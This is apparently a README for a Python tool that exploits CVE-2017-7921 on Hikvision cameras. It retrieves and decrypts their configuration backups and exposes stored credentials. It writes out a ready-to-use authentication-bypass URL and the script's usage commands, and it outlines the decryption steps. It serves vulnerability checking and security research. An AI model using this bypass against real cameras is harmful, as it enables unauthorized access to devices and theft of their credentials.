# Hikvision Configuration Decryption Hack

A Python utility for retrieving and decrypting Hikvision camera configuration backups on devices affected by **CVE-2017-7921**.

Compatibility depends on the camera model and firmware version. For older firmware versions, you may also want to check [hikvision-keygen](https://github.com/nnsee/hikvision-keygen).

## Tested Device

- **Model:** DS-2CD2322WD-I
- **Firmware:** V5.4.3

## Check if Your Device Is Vulnerable

Open the following URL in your browser, replacing `<camera_ip>` with your camera's IP address:

```text
http://<camera_ip>/System/configurationFile?auth=YWRtaW46MTEK
```

For example:

```text
http://192.168.0.14/System/configurationFile?auth=YWRtaW46MTEK
```

If the camera responds by downloading a file named `configurationFile`, it may be vulnerable to CVE-2017-7921.

**Note:** A successful download is an initial indication, not definitive proof that the entire vulnerability can be exploited.

## Requirements

- Python 3
- OpenSSL
- Linux or Windows with WSL

## Usage

Run the script with the camera's IP address:

```bash
python3 hack.py <camera_ip>
```

Example:

```bash
python3 hack.py 192.168.0.14
```
The script retrieves the camera configuration and processes the downloaded file. The resulting file is:

```text
configuration_decrypted.bin
```

You can inspect its contents using:

```bash
strings configuration_decrypted.bin
```

This may expose sensitive configuration information, including stored credentials, depending on the firmware and configuration format.

## Decrypting the Configuration Manually (Explanation)

The decryption process consists of three steps:

1. Prepare the configuration file by adding the required block padding.
2. Decrypt the data using AES-128-ECB.
3. Apply the additional XOR transformation.

## Disclaimer

This project is intended for educational purposes and authorized security research.

Only test devices that you own or have explicit permission to assess. Exposing or accessing camera credentials without authorization may violate applicable laws and privacy rights.
